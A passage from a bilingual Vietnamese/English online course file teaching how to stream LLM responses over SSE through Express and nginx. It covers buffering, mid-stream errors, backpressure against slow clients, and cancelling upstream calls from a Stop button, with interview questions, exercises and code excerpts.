<li><strong>[Fresher / 1 năm] "Chat AI chạy trên <code>localhost</code> chữ hiện từng từ rất mượt, nhưng deploy lên VPS qua Express + nginx + Cloudflare thì màn hình trắng 8 giây rồi cả đoạn văn hiện ra cùng một lúc. Bạn điều tra theo thứ tự nào?"</strong>
<br><em>Câu trả lời mẫu:</em> Kiểm tra từng tầng giữ đệm từ trong ra ngoài: (1) Code Express — xem có vô tình gom hết mảng mới ghi không, đã gọi <code>res.flushHeaders()</code> chưa; (2) Middleware nén — chạy thử <code>curl -N --compressed</code> xem gzip/brotli có đang giữ đệm không, bỏ qua nén cho <code>text/event-stream</code> và thêm <code>Cache-Control: no-cache, no-transform</code>; (3) nginx — kiểm tra <code>X-Accel-Buffering: no</code> và <code>proxy_buffering off; gzip off;</code> ở khối <code>location</code>; (4) Cổng LLM upstream — đo TTFT và độ trải (spread) xem có phải chính cổng AI đang trả "stream giả" dồn cục không.
<br><em>Câu hỏi đào sâu "vì sao":</em> "Vì sao gõ <code>curl</code> trơn lại chạy ngon mà mở Chrome lại đứng hình?" (Gợi ý: Chrome tự gửi <code>Accept-Encoding: gzip, deflate, br</code> nên kích hoạt bộ đệm nén gzip, còn <code>curl</code> trơn không gửi trừ khi thêm cờ <code>--compressed</code>.)
<br><em>Lỗi trả lời hay gặp:</em> Đổ lỗi ngay cho React render chậm hoặc đòi đập đi viết lại bằng WebSocket mà chưa kiểm tra gzip và cấu hình nginx.</li>

<li><strong>[1–2 năm] "Express đã gửi <code>HTTP 200 OK</code> và chuyển tiếp được 40% câu trả lời AI thì nhà cung cấp LLM đột ngột rớt kết nối hoặc ném lỗi giữa chừng. Backend và frontend xử lý thế nào?"</strong>
<br><em>Câu trả lời mẫu:</em> Khi <code>res.headersSent === true</code>, server không thể quay lại đổi mã HTTP thành <code>500</code> — gọi <code>res.status(500)</code> sẽ văng lỗi <code>ERR_HTTP_HEADERS_SENT</code>. Thay vào đó, luôn giữ cờ <code>sawTerminal</code> (vì đứt TCP gọn gàng làm vòng <code>for await</code> thoát êm không ném ngoại lệ), phát một khung <code>event: error</code> có mã lỗi ứng dụng đã lọc sạch (không stack trace, không lộ API key), và trong <code>finally</code> dọn <code>clearInterval</code> nhịp tim, gọi <code>res.end()</code>, trả lại slot đồng thời. Frontend thấy <code>event: error</code> sẽ hiện thông báo lỗi kèm nút thử lại thay vì lưu câu trả lời cụt ngủn là hoàn tất.
<br><em>Câu hỏi đào sâu "vì sao":</em> "Còn lỗi xảy ra <em>trước</em> khi stream bắt đầu như 429 thì sao?" (Gợi ý: kiểm tra input/auth và mở lời gọi upstream trước khi đẩy header SSE <code>200</code> nếu độ trễ mở kết nối chấp nhận được, để lỗi sớm <code>400/401/429</code> vẫn trả đúng mã HTTP JSON và <code>Retry-After</code>.)
<br><em>Lỗi trả lời hay gặp:</em> Gọi <code>res.status(500)</code> thẳng trong <code>catch</code> mà không kiểm <code>res.headersSent</code>, hoặc quên dọn <code>setInterval</code> heartbeat gây rò rỉ bộ nhớ.</li>

<li><strong>[3+ năm / Senior] "Hàng trăm người dùng stream AI đồng thời trên một VPS giới hạn RAM, trong đó có người dùng mạng di động chập chờn hoặc kẻ xấu cố tình đọc cực chậm. Bạn bảo vệ RAM Node.js và tiền token upstream bằng cách nào?"</strong>
<br><em>Câu trả lời mẫu:</em> Kết hợp bốn lớp: (1) Chốt đồng thời trước khi mở stream (trần theo từng user và trần toàn server, dùng Redis khi chạy nhiều instance); (2) Tôn trọng áp suất ngược (backpressure) của stream Node.js — khi <code>res.write()</code> trả <code>false</code>, tạm dừng vòng đọc upstream và đua <code>'drain'</code> với một <code>drainTimeoutMs</code> nghiêm ngặt cùng <code>'close'</code>; quá hạn thì gọi <code>res.destroy()</code> và <code>abortController.abort()</code> cắt luôn lời gọi LLM upstream để dừng đốt token; (3) Đặt trần thời lượng tối đa của mỗi stream và trần ký tự <code>maxChars</code>; (4) Chạy HTTP/2 ở lớp biên để người dùng thật mở nhiều tab không đụng trần 6 kết nối của HTTP/1.1.
<br><em>Câu hỏi đào sâu "vì sao":</em> "Tại sao chỉ chờ sự kiện <code>'drain'</code> mà không có timeout vẫn chưa đủ?" (Gợi ý: Kẻ tấn công ngừng đọc mãi mãi khiến cửa sổ TCP không bao giờ vơi, chờ <code>'drain'</code> vô hạn sẽ ghim chết socket upstream, slot đồng thời và RAM.)
<br><em>Lỗi trả lời hay gặp:</em> Phớt lờ giá trị trả về boolean của <code>res.write()</code> hoặc nghĩ TCP tự biết dừng vòng <code>for await</code> của bạn khi client đọc chậm.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy lần lượt cả 4 script demo trên máy bạn (Node 22+): từ <code>node chay/llm-3-3-sse-web/01-relay-sse-express-chuan-hoa.mjs</code> tới <code>04-phong-thu-sse-injection-va-slow-client.mjs</code> và quan sát trực tiếp thời gian đo thực tế.</li>
<li>Mở <code>chay/llm-3-3-sse-web/02-do-buffer-va-gzip-va-proxy.mjs</code>. Ở route <code>/bad/gzip-no-flush</code>, thêm lệnh <code>gzip.flush(zlib.constants.Z_SYNC_FLUSH)</code> ngay sau mỗi <code>gzip.write(...)</code> rồi chạy lại. So sánh các cột <code>first</code>, <code>spread</code> và <code>Verdict</code> của kịch bản B trước và sau khi sửa.</li>
<li>Mở <code>chay/llm-3-3-sse-web/03-dong-ket-noi-va-loi-giua-luong.mjs</code>. Thêm kịch bản thứ 6 với <code>mode: 'auth_fail'</code>: nối thêm nhánh cho <code>extraHeaders</code> ở Pha 2 để gửi <code>{ 'x-gia-loi': '401' }</code> khi <code>mode === 'auth_fail'</code> (vì chỉ <code>mid_drop</code>, <code>mid_error</code> và <code>slow_prefill</code> mới đi sang máy chủ thử cục bộ, nên <code>auth_fail</code> tự động đi vào <code>oaNormal</code> — tức máy chủ LLM giả). Kiểm chứng handler Express ánh xạ nó thành <code>HTTP 502</code> (hoặc <code>503</code>) JSON <em>mà không làm lộ</em> mã <code>401</code> hay thông tin khoá API ra trình duyệt, đồng thời vẫn giữ <code>activeStreams=0</code> và <code>activeHeartbeats=0</code>.</li>
<li>Mở <code>chay/llm-3-3-sse-web/04-phong-thu-sse-injection-va-slow-client.mjs</code>. Giảm <code>drainTimeoutMs</code> từ <code>180</code> xuống <code>60</code> trong URL của client đọc chậm rồi chạy lại. Quan sát <code>duration</code> của <code>slow_attacker</code> giảm khoảng 120 ms (từ ~213 ms xuống ~93 ms) và huỷ lời gọi LLM upstream sớm hơn — trong khi <code>chunksWritten</code> vẫn giữ khoảng ~21/120 vì 21 chunk × 64 KiB đầu (~1,37 MB, ghi với <code>treMs: 0</code> chỉ mất ~33 ms) đã trôi thẳng vào bộ đệm TCP kernel của hệ điều hành trước khi nghẽn ở chunk tiếp theo (nên <code>chunksWritten</code> do dung lượng bộ đệm TCP quyết định, không phải <code>drainTimeoutMs</code>).</li>
</ol>
<p><strong>Đạt khi:</strong> Kịch bản B trong <code>02-do-buffer-va-gzip-va-proxy.mjs</code> chuyển từ <code>BUFFERED_DUMP</code> (spread 0%) sang <code>REAL_STREAMING</code> (spread &gt;40%), kịch bản thứ 6 bạn thêm vào <code>03-dong-ket-noi-va-loi-giua-luong.mjs</code> trả <code>HTTP 502</code> JSON với <code>activeStreams=0</code> và <code>activeHeartbeats=0</code>, và <code>04-phong-thu-sse-injection-va-slow-client.mjs</code> ngắt <code>slow_attacker</code> nhanh hơn ~120 ms (giảm <code>duration</code>, <code>chunksWritten</code> vẫn ~21/120) với <code>upstreamAborted=true</code> kèm <code>huy: true</code> trong <code>llm.nhatKy</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">SSE Relay (tầng chuyển tiếp SSE)</span><span class="v">Endpoint backend (Express/FastAPI) đứng giữa trình duyệt và nhà cung cấp LLM để giấu API key, kiểm quyền/hạn mức và chuẩn hoá sự kiện stream.</span></div>
<div class="kv"><span class="k">Normalized Event Contract (hợp đồng sự kiện chuẩn hoá)</span><span class="v">Bộ sự kiện SSE thống nhất của riêng app (<code>meta</code>, <code>delta</code>, <code>done</code>, <code>error</code>), tách biệt hoàn toàn khỏi định dạng dây mạng riêng của OpenAI hay Anthropic.</span></div>
<div class="kv"><span class="k">Buffering (giữ đệm)</span><span class="v">Hành động gom các mẩu dữ liệu nhỏ vào bộ nhớ tạm trước khi đẩy đi tiếp (ở code, gzip hoặc nginx), làm chữ AI bị đứng hình rồi đổ ra cùng một lúc.</span></div>
<div class="kv"><span class="k">X-Accel-Buffering: no</span><span class="v">Header phản hồi HTTP ra lệnh cho nginx tắt giữ đệm phản hồi đối với riêng request streaming đó.</span></div>
<div class="kv"><span class="k">res.flushHeaders()</span><span class="v">Hàm của Node.js HTTP đẩy ngay dòng trạng thái và bộ header ra socket TCP trước khi mẩu body đầu tiên tới.</span></div>
<div class="kv"><span class="k">Heartbeat (nhịp tim <code>: ping</code>)</span><span class="v">Dòng chú thích SSE gửi định kỳ (bộ phân tích bỏ qua) giúp kết nối không bị nginx/Cloudflare cắt khi model suy luận lâu.</span></div>
<div class="kv"><span class="k">Backpressure (áp suất ngược / <code>drain</code>)</span><span class="v">Tín hiệu <code>res.write() === false</code> báo bộ đệm gửi tới client đã đầy; tạm dừng chờ <code>'drain'</code> (có hẹn giờ) giúp bảo vệ RAM VPS.</span></div>
<div class="kv"><span class="k">SSE Frame Injection (tiêm khung SSE)</span><span class="v">Lỗ hổng khi ký tự xuống dòng chưa thoát trong chuỗi <code>data:</code> trần phá vỡ ranh giới khung và giả mạo sự kiện SSE; chặn triệt để bằng <code>JSON.stringify()</code>.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Tuyệt đối không gọi API LLM thẳng từ trình duyệt — chuyển tiếp mọi stream qua backend bằng <code>POST</code> + <code>fetch</code> + <code>ReadableStream</code> thay vì <code>GET</code> <code>EventSource</code>, và chuẩn hoá luồng OpenAI/Anthropic về một hợp đồng SSE chung (<code>meta</code>, <code>delta</code>, <code>done</code>, <code>error</code>).</li>
<li>Trải nghiệm streaming bị phá hỏng chỉ cần <em>một</em> trong bốn tầng giữ đệm: code Express tự gom, middleware gzip/brotli, <code>proxy_buffering</code> của nginx hoặc biến đổi của CDN — hãy bỏ qua nén cho <code>text/event-stream</code>, gửi <code>Cache-Control: no-cache, no-transform</code> + <code>X-Accel-Buffering: no</code>, gọi <code>res.flushHeaders()</code> và cấu hình <code>proxy_buffering off; gzip off;</code> trên nginx.</li>
<li>Kiểm tra dữ liệu đầu vào, xác thực và hạn mức <em>trước</em> khi gửi header SSE <code>HTTP 200</code>; khi <code>res.headersSent</code> đã là <code>true</code> thì không bao giờ gọi <code>res.status(500)</code> mà phải phát <code>event: error</code> đã lọc sạch.</li>
<li>Luôn phát hiện đứt luồng êm giữa chừng bằng cờ <code>sawTerminal</code>, gửi nhịp tim <code>: ping</code> định kỳ khi model chờ lâu, và dọn sạch timer + gọi <code>res.end()</code> + giải phóng slot đồng thời trong khối <code>finally</code>.</li>
<li>Luôn đóng gói payload SSE bằng <code>JSON.stringify()</code> để chặn tiêm khung xuống dòng (SSE injection), và kiểm soát áp suất ngược (<code>res.write() === false</code> ⇒ chờ <code>'drain'</code> có hẹn giờ) để client đọc chậm không làm tràn RAM VPS hay đốt token thừa.</li>
<li>Bước tiếp theo ở <a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Bài 3.4</a>: huỷ stream giữa chừng từ nút Dừng hoặc đóng tab trình duyệt xuyên tới tận nhà cung cấp LLM.</li>
</ul>

<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Đặc tả WHATWG HTML — Server-Sent Events</span><span class="lc-sub">Tài liệu chuẩn chính thức về định dạng khung text/event-stream, dòng chú thích giữ kết nối, quy tắc xử lý dấu xuống dòng và cơ chế nối lại.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">🌐</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Server-sent events</span><span class="lc-sub">Tài liệu tham khảo thực hành cho trình duyệt về luồng sự kiện SSE, giới hạn của EventSource và lưu ý kết nối song song HTTP/1.1 vs HTTP/2.</span></span>
</a>
<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OpenAI API Reference — Chat Completions (Streaming)</span><span class="lc-sub">Tài liệu chính thức về tham số stream: true, stream_options.include_usage, cấu trúc chunk delta và mã finish_reason.</span></span>
</a>
<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📙</span>
  <span class="lc-body"><span class="lc-title">Anthropic Docs — Messages API &amp; Streaming</span><span class="lc-sub">Tài liệu chính thức về chuỗi sự kiện streaming của Claude (message_start, content_block_delta, message_delta, message_stop, ping).</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Chuẩn bảo mật ứng dụng LLM gồm LLM05 (Improper Output Handling) và LLM10 (Unbounded Consumption) áp trực tiếp cho endpoint streaming công khai.</span></span>
</a>
</div>
`,
    },
    {
      title: "3.4 — Cancelling a stream mid-flight|||3.4 — Huỷ một stream giữa chừng",
      slug: "llm-3-4-huy-stream",
      type: "LESSON",
      isFreePreview: true,
      description: "Nối chuỗi huỷ hai chặng từ nút Dừng/đóng tab (AbortController, useRef, turnId) qua nginx (proxy_ignore_client_abort off) và Express (res.on('close') + AbortSignal.any) tới tận SDK OpenAI/Anthropic để dừng sinh token thừa, giữ nguyên chữ đã nhận và chặn trò huỷ giữa chừng để trốn hạn mức.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 3 · Lesson 3.4 · Streaming responses</span>
<h2>Cancelling an LLM stream mid-flight: from the browser Stop button to the provider API without burning tokens</h2>
<p class="lead">In <a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a>, your Express backend started forwarding live LLM tokens to the browser over SSE without buffering. Now imagine the user sees the first two lines, realizes they asked the wrong question, and clicks <strong>Stop</strong> — or simply closes the browser tab. If you only abort <code>fetch</code> in the browser, your backend keeps reading the LLM stream in the background and your credit card pays for every remaining token. This lesson teaches you how to wire a complete two-leg cancellation chain from the frontend <code>AbortController</code>, through nginx and Express (<code>res.on('close')</code>), all the way to OpenAI and Anthropic SDKs — while preserving partial text cleanly and preventing cancel-to-bypass-quota abuse.</p>

<h3>1. What happens when a user clicks "Stop" or closes the tab — and the "zombie stream" billing nightmare</h3>
<p>Picture a live phone interpreter who charges you <strong>per word spoken</strong>. You call them through an assistant sitting next to you (your Express backend). After ten seconds, you realize you gave the wrong topic, so you hang up your intercom to the assistant and walk out of the room. If your assistant forgets to tell the interpreter on the other line to stop talking, the interpreter keeps reciting a five-minute explanation into an empty receiver — and bills you for every single word.</p>
<p>That exact failure mode happens in LLM apps every day, and engineers call it a <strong>zombie stream</strong> (an orphaned backend stream that keeps pulling tokens from the LLM provider after the user has already left). There are <strong>three real triggers</strong> in every chat product like <strong>LabFlow</strong> (your SWP391 lab-booking assistant):</p>
<ul>
<li><strong>Explicit Stop click:</strong> The user sees the assistant heading in the wrong direction — or already got the room number they needed in the first sentence — and presses the Stop button.</li>
<li><strong>Tab close, refresh, or route navigation:</strong> The user closes the browser tab, hits F5, or switches to another page in your React app. No Stop button handler runs; the browser simply drops the TCP connection.</li>
<li><strong>Superseding prompt:</strong> While reply #1 is still streaming, the user edits their prompt or sends question #2. If you do not cancel reply #1 before opening reply #2, two streams race and interleave tokens into the same chat bubble.</li>
</ul>
<p>A zombie stream hurts you in <strong>three ways at once</strong>: (1) wasted output tokens billed by the provider (remember output tokens are typically much more expensive per million than input tokens), (2) pinned server connections and RAM on a small VPS (cuongthai.com runs its entire stack on a single 6 GB RAM VPS behind Cloudflare and nginx), and (3) exhausted per-user concurrency slots or provider rate limits (HTTP 429) for real active users.</p>

<div class="note-ct"><p><strong>Operational context from cuongthai.com:</strong> On cuongthai.com, AI calls sit behind Cloudflare → nginx → Docker Compose (Next.js + Express + PostgreSQL + Redis) on one 6 GB RAM VPS, protected by per-user daily token caps and two-tier daily spend caps (soft cap cuts background jobs, hard cap cuts everything). If zombie streams keep generating after users close tabs, they silently eat into daily spend budgets and hold open Express sockets and concurrency slots that legitimate users need.</p></div>

<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Leg 1a</span><span class="lz-t">User triggers stop</span><span class="lz-d">Clicks Stop (<code>clientAbort.abort()</code>), sends a newer prompt, or closes the browser tab.</span></div>
<div class="lz-step"><span class="lz-k">Leg 1b</span><span class="lz-t">Browser closes HTTP/TCP</span><span class="lz-d"><code>fetch</code> cancels the stream reader and closes the client-side connection toward Cloudflare and nginx.</span></div>
<div class="lz-step"><span class="lz-k">Bridge</span><span class="lz-t">Proxy forwards disconnect</span><span class="lz-d">With <code>proxy_ignore_client_abort off</code> (nginx default), nginx closes the upstream socket to Express.</span></div>
<div class="lz-step"><span class="lz-k">Leg 2a</span><span class="lz-t">Express detects early close</span><span class="lz-d"><code>res.on('close')</code> fires while <code>!res.writableEnded</code> and calls <code>upstreamAbort.abort()</code>.</span></div>
<div class="lz-step"><span class="lz-k">Leg 2b</span><span class="lz-t">SDK tears down LLM socket</span><span class="lz-d">OpenAI/Anthropic SDK aborts the upstream HTTP stream so the provider stops generating remaining tokens.</span></div>
</div>

<h4>Step-by-step live run 1: Zombie stream vs end-to-end cancellation (measured on Express 5 + OpenAI SDK)</h4>
<p><em>Note on all demos in this lesson:</em> Outputs below were executed locally against the course's mock LLM server (<code>cong-cu/llm-gia.mjs</code>) on macOS arm64, Node v26.8.1 (single run; millisecond timings will vary on your machine). Real model wording will differ, but the HTTP/SSE transport, <code>AbortController</code> behavior, Express 5 socket lifecycle, and official SDKs (<code>openai</code> v5.23.2 and <code>@anthropic-ai/sdk</code> v1.15.0) are identical to production — on your machine, swap <code>baseURL</code> and supply a real API key via environment variables. (Node 22 LTS runs <code>.mjs</code> directly as shown; for <code>.ts</code> files, Node 22.18+ / 23.6+ runs them natively, while older Node 22 needs <code>--experimental-strip-types</code>.)</p>
<p>Let us run two endpoints side by side in <code>chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs</code>: <code>/api/chat/naive</code> (no <code>res.on('close')</code>, no <code>signal</code>) and <code>/api/chat/cancellable</code> (properly bridged). In both cases, the client clicks Stop right after receiving 5 deltas:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs (excerpt: naive vs cancellable endpoints)</span>
<span class="tok-comment">// ── 1. NAIVE ENDPOINT: forgets to forward client disconnect to upstream LLM ──</span>
app.post('/api/chat/naive', async (req, res) =&gt; {
  const t0 = Date.now();
  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  <span class="tok-comment">// TRAP: no res.on('close') listener and no AbortController passed to OpenAI SDK</span>
  const stream = await openai.chat.completions.create({
    model: 'MODEL_CHAT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [{ role: 'user', content: req.body.message }],
  });

  let readCount = 0;
  for await (const chunk of stream) {
    const text = chunk.choices?.[0]?.delta?.content;
    if (text) {
      readCount++;
      sendSse(res, 'delta', { text }); <span class="tok-comment">// client already left, yet loop keeps pulling all tokens!</span>
    }
  }
  sendSse(res, 'done', { finishReason: 'stop' });
  if (!res.writableEnded) res.end();
  serverStats.naive = { backendChunksRead: readCount, backendDurationMs: Date.now() - t0, finishedNormally: true };
});

<span class="tok-comment">// ── 2. CANCELLABLE ENDPOINT: listens on res.on('close') and aborts LLM call immediately ──</span>
app.post('/api/chat/cancellable', async (req, res) =&gt; {
  const t0 = Date.now();
  res.status(200);
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  res.setHeader('X-Accel-Buffering', 'no');
  res.flushHeaders();

  const upstreamAbort = new AbortController();
  res.on('close', () =&gt; {
    if (!res.writableEnded) {
      upstreamAbort.abort(new Error('CLIENT_DISCONNECTED'));
    }
  });

  let readCount = 0;
  try {
    const stream = await openai.chat.completions.create(
      {
        model: 'MODEL_CHAT',
        stream: true,
        stream_options: { include_usage: true },
        messages: [{ role: 'user', content: req.body.message }],
      },
      { signal: upstreamAbort.signal },
    );

    for await (const chunk of stream) {
      if (upstreamAbort.signal.aborted) break;
      const text = chunk.choices?.[0]?.delta?.content;
      if (text) {
        readCount++;
        sendSse(res, 'delta', { text });
      }
    }
    if (!upstreamAbort.signal.aborted) sendSse(res, 'done', { finishReason: 'stop' });
  } catch (err) {
    if (!upstreamAbort.signal.aborted) {
      sendSse(res, 'error', { code: 'UPSTREAM_FAILED', message: err.message });
    }
  } finally {
    if (!res.writableEnded) res.end();
    serverStats.cancellable = {
      backendChunksRead: readCount,
      backendDurationMs: Date.now() - t0,
      upstreamAborted: upstreamAbort.signal.aborted,
      finishedNormally: !upstreamAbort.signal.aborted,
    };
  }
});</code></pre>

<pre><code class="language-bash">node chay/llm-3-4-huy-stream/01-zombie-stream-vs-huy-xuyen-suot.mjs</code></pre>
<div class="out">=== Demo 1: Zombie stream vs Huỷ xuyên suốt (client bấm Dừng sau 5 delta) ===
[A. Naive]       clientDeltas=5 (dừng ở 133ms) | backendRead=105 chunks | backendAlive=2079ms | llm.huy=false
[B. Cancellable] clientDeltas=5 (dừng ở 111ms) | backendRead=5 chunks | backendAlive=110ms | llm.huy=true
Giữ lại ở UI: "Hướng dẫn chi tiết quy"
Chênh lệch sinh thừa: 105 vs 5 chunks (tiết kiệm ~95% lượng chunk phía sau)
LLM nhatKy: [{"model":"MODEL_CHAT","stream":true,"trangThai":200,"huy":false},{"model":"MODEL_CHAT","stream":true,"trangThai":200,"huy":true}]</div>

<p>Read those two lines closely. In <strong>[A. Naive]</strong>, the user stopped at <code>133 ms</code> after 5 deltas, yet the Express handler stayed alive for <code>2079 ms</code> (nearly <strong>16 times longer</strong>), pulled all <code>105 chunks</code> from the LLM, and the mock LLM server logged <code>huy: false</code> — meaning the provider ran to full completion and billed every token. In <strong>[B. Cancellable]</strong>, Express detected the disconnect at <code>110 ms</code>, tore down the upstream socket, stopped at <code>5 chunks</code> (cutting roughly 95% of the remaining generation), and the LLM logged <code>huy: true</code>.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — assuming <code>clientAbort.abort()</code> in React automatically stops the LLM provider.</strong> Calling <code>abort()</code> in the browser only severs <em>Leg 1</em> (Browser ↔ Express). Node.js does <strong>not</strong> automatically propagate a closed client response socket into your outgoing <code>openai.chat.completions.create()</code> or <code>fetch()</code> call. Unless your backend explicitly bridges <code>res.on('close')</code> to a server-side <code>AbortController</code>, every Stop click spawns a paid zombie stream.</p></div>

<h3>2. Client side: AbortController for the Stop button, tab close, and superseding prompts</h3>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/react/learn?lessonSlug=rx-6-1-fetch">React — Lesson 6.1 (Fetching in effects, and why it hurts: MSW, real race conditions, AbortController)</a>: how <code>new AbortController()</code> pairs a <code>signal</code> with <code>abort()</code>, how aborting cancels an in-flight <code>fetch</code> in DevTools Network, and why you must check <code>controller.signal.aborted</code> instead of <code>err instanceof DOMException</code> across browser/test runtimes. Rather than repeating <code>useEffect</code> GET races, this section focuses on what is <strong>unique to streaming LLM chat</strong>.</p></div>

<p>Cancelling an LLM chat stream on the frontend differs from cancelling a normal JSON <code>GET</code> request in <strong>four critical ways</strong>:</p>
<ol>
<li><strong>Driven by user actions, stored in a <code>useRef</code> — not <code>useEffect</code>:</strong> Sending a chat message happens inside an <code>onSubmit</code> handler, and stopping happens inside an <code>onClick</code> handler. Store the active <code>AbortController</code> in a <code>useRef</code> (updating a ref does not trigger unnecessary re-renders), and add a single unmount cleanup <code>useEffect(() =&gt; () =&gt; controllerRef.current?.abort(), [])</code> so navigating away cancels any active stream.</li>
<li><strong>Two cancellation phases on the wire:</strong> Clicking Stop while the model is still in <em>prefill</em> (reading and processing your full input prompt before emitting token #1 — the TTFT window from <a href="/courses/llm-apps/learn?lessonSlug=llm-3-1-vi-sao-streaming">Lesson 3.1</a>, before HTTP 200 headers arrive) rejects <code>await fetch(...)</code> itself. Clicking Stop <em>mid-stream</em> rejects <code>await reader.read()</code>. Your <code>try / catch / finally</code> must handle both cleanly and call <code>reader.cancel()</code> + <code>reader.releaseLock()</code> in <code>finally</code> so no browser stream lock leaks.</li>
<li><strong>Keep partial text, never show a red error banner:</strong> When a JSON <code>GET</code> aborts, you discard the response. When an AI chat stream aborts after 40 words, the user expects those 40 words to <strong>stay visible on screen</strong> with a calm status like <code>stopped</code> ("Đã dừng tạo") — never overwritten by a scary red "Network error!" alert, and <strong>never</strong> auto-retried!</li>
<li><strong>Supersede protection with a monotonic <code>turnId</code>:</strong> When a user sends Turn 2 while Turn 1 is still streaming, call <code>stop()</code> on Turn 1 AND increment a <code>turnId</code> counter. Every state update checks <code>if (turnId !== activeTurnId) return</code> so any late microtask from Turn 1 can never pollute Turn 2's bubble.</li>
</ol>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">idle</div><div class="lz-nsub">No active controller; Send button enabled, Stop button hidden.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">connecting (prefill / TTFT)</div><div class="lz-nsub"><code>fetch(POST, { signal })</code> in flight; Stop button enabled immediately so user can cancel slow prefill before token #1 arrives.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">streaming</div><div class="lz-nsub"><code>reader.read()</code> appending deltas with <code>TextDecoder({ stream: true })</code>; Stop button visible.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">stopped (user cancelled)</div><div class="lz-nsub"><code>controller.signal.aborted === true</code>; partial text preserved intact, <code>uiError = null</code>, reader cancelled, Stop switches back to Send.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">completed / error</div><div class="lz-nsub">Reached <code>event: done</code> normally, OR a genuine non-abort error occurred (show retryable error message).</div></div></div>
</div>

<h4>Step-by-step live run 2: Testing all three client cancellation scenarios with Web Streams</h4>
<p>Node 22+ / 26+ ships the exact same <code>fetch</code>, <code>AbortController</code>, <code>ReadableStream</code>, and <code>TextDecoder</code> APIs as modern browsers. In <code>chay/llm-3-4-huy-stream/02-client-abort-cac-pha-va-giu-text.mjs</code>, we run our <code>createChatClient</code> state machine through three real scenarios: (A) cancelling during prefill before headers arrive, (B) cancelling mid-stream after 6 deltas while preserving Vietnamese UTF-8 text, and (C) firing Turn 2 while Turn 1 is mid-sentence:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/llm-3-4-huy-stream/02-client-abort-cac-pha-va-giu-text.mjs (excerpt: client state machine)</span>
  function stop(reason = 'USER_STOP') {
    if (activeController &amp;&amp; !activeController.signal.aborted) {
      activeController.abort(new Error(reason));
    }
  }

  async function send(message, { onDelta } = {}) {
    <span class="tok-comment">// Sending a new prompt immediately cancels the previous turn</span>
    stop('SUPERSEDED_BY_NEW_TURN');

    const turnId = ++activeTurnId;
    const controller = new AbortController();
    activeController = controller;
    state.status = 'connecting';
    state.text = '';
    state.uiError = null;
    state.deltas = 0;
    state.abortedPhase = null;

    let reader = null;
    let sawDone = false;
    let sawServerError = false;
    try {
      const resp = await fetch(&#96;&#36;{baseUrl}/api/chat/stream&#96;, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ message }),
        signal: controller.signal,
      });
      if (!resp.ok) throw new Error(&#96;HTTP_&#36;{resp.status}&#96;);
      if (turnId !== activeTurnId) return { ...state };

      state.status = 'streaming';
      reader = resp.body.getReader();
      const decoder = new TextDecoder('utf-8');
      let buf = '';

      while (true) {
        const { value, done } = await reader.read();
        if (done) break;
        if (turnId !== activeTurnId || controller.signal.aborted) break;

        buf += decoder.decode(value, { stream: true });
        const frames = buf.split('&#92;n&#92;n');
        buf = frames.pop() ?? '';

        for (const frame of frames) {
          const eventLine = frame.split('&#92;n').find((l) =&gt; l.startsWith('event:'));
          const dataLine = frame.split('&#92;n').find((l) =&gt; l.startsWith('data:'));
          if (!dataLine) continue;
          const ev = eventLine ? eventLine.slice(6).trim() : 'message';
          const payload = JSON.parse(dataLine.slice(5).trim());

          if (ev === 'delta' &amp;&amp; payload.text) {
            state.text += payload.text;
            state.deltas++;
            onDelta?.(state.deltas, payload.text);
          } else if (ev === 'done') {
            sawDone = true;
            state.status = 'completed';
          } else if (ev === 'error') {
            sawServerError = true;
            state.status = 'error';
            state.uiError = payload.code ?? payload.message ?? 'STREAM_ERROR';
            break;
          }
        }
        if (sawServerError || sawDone || controller.signal.aborted) break;
      }

      if (turnId === activeTurnId &amp;&amp; !sawDone &amp;&amp; !sawServerError) {
        if (controller.signal.aborted) {
          state.status = 'stopped';
          state.abortedPhase = 'mid_stream';
        } else {
          <span class="tok-comment">// Stream closed early without event: done (dropped TCP) =&gt; never misreport as completed</span>
